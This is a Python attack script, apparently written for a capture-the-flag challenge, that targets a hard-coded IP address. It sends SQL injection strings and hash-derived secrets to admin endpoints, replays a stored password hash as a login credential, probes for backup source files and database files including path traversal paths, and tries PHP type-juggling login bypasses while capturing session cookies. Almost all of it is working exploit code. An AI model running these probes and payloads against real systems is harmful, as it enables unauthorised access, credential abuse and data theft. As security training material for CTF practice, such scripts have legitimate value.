# -*- coding: utf-8 -*-
"""Credential-in-request attempts on admin handlers + source probes."""
import hashlib, json, time, requests, urllib3, urllib.parse
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close", "Accept": "*/*"}
API = "/lp-json/lp/v2"
USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"


def call(method, path, **kw):
    kw.setdefault("timeout", 25)
    kw.setdefault("allow_redirects", False)
    for i in range(3):
        try:
            return requests.request(method, BASE + path, headers=UA, **kw)
        except Exception:
            time.sleep(0.6 * (i + 1))
    return None


def show(label, r):
    if r is None:
        print("%-58s CONN" % label); return None
    t = r.text.strip()
    flag = "***" if ('"flag"' in t or "FLAG" in t or "flag{" in t or "isctf" in t.lower()) else ""
    print("%-58s %-4s len=%-5d %s %s" % (label, r.status_code, len(t), flag, t[:150].replace("\n", " ")))
    return r


print("=== 1. admin/stats?secret=<sqli / hash-derived>")
derived = [HASH, hashlib.md5(HASH.encode()).hexdigest(), hashlib.sha1(HASH.encode()).hexdigest(),
           hashlib.sha256(HASH.encode()).hexdigest(), hashlib.md5(USER.encode()).hexdigest(),
           hashlib.sha1(USER.encode()).hexdigest(),  # 40 hex
           hashlib.md5((USER + HASH).encode()).hexdigest(),
           hashlib.sha256((USER + HASH).encode()).hexdigest(),
           "1' or '1'='1", "1) or (1=1", "' or 1=1-- -", "1 or 1=1", "%", "*"]
for s in derived:
    show("stats?secret=" + s[:34], call("GET", API + "/admin/stats?secret=" + requests.utils.quote(s, safe="")))

print()
print("=== 2. user_login/user_pass pair on admin handlers (plain compare with stored hash)")
pairs = [
    {"user_login": USER, "user_pass": HASH},
    {"user_login": USER, "user_pass": "adm_7f59bf"},
    {"username": USER, "password": HASH},
    {"user": USER, "pass": HASH},
    {"user_login": USER, "user_pass": HASH, "secret": HASH},
]
for ep in ("/admin/options", "/admin/stats"):
    for p in pairs:
        show(ep + "?" + list(p)[0] + "(q)", call("GET", API + ep + "?" + urllib.parse.urlencode(p)))
        show(ep + " (form)", call("POST", API + ep, data=p))
        show(ep + " (json)", call("POST", API + ep, json=p,
                                  headers=dict(UA, **{"Content-Type": "application/json"})))

print()
print("=== 3. webroot source probes")
for p in ["/index.phps", "/index.php~", "/index.php.save", "/index.php.bak", "/index.php.orig",
          "/index.php.txt", "/.index.php.swp", "/src/index.php", "/app/src/index.php",
          "/%2e%2e/app/src/index.php", "/../app/src/index.php", "/Theme.php", "/src/Theme.php",
          "/core/BatchServer.php", "/db/Database.php", "/src/core/BatchServer.php",
          "/src/db/Database.php", "/config/app.php", "/src/config.php", "/app/config.php",
          "/appdata/app.db", "/tmp/appdata/app.db", "/data/app.db"]:
    r = call("GET", p)
    if r is None:
        print("%-32s CONN" % p); continue
    if r.status_code != 404 or "json" in r.headers.get("Content-Type", ""):
        print("%-32s %s len=%d ct=%s" % (p, r.status_code, len(r.text), r.headers.get("Content-Type")))

print()
print("=== 4. login type juggling")
for up in ["0", "-0", "==0", "0e0", " ", "\x00", "*"]:
    r = call("POST", "/login", data={"user_login": USER, "user_pass": up})
    show("login pass=%r" % up, r)
    if r is not None and r.headers.get("Set-Cookie"):
        print("   COOKIE:", r.headers.get("Set-Cookie"))
for up in ["0", "0e0"]:
    r = call("POST", "/login", data={"user_login": "0", "user_pass": up})
    show("login user=0 pass=%r" % up, r)
    if r is not None and r.headers.get("Set-Cookie"):
        print("   COOKIE:", r.headers.get("Set-Cookie"))

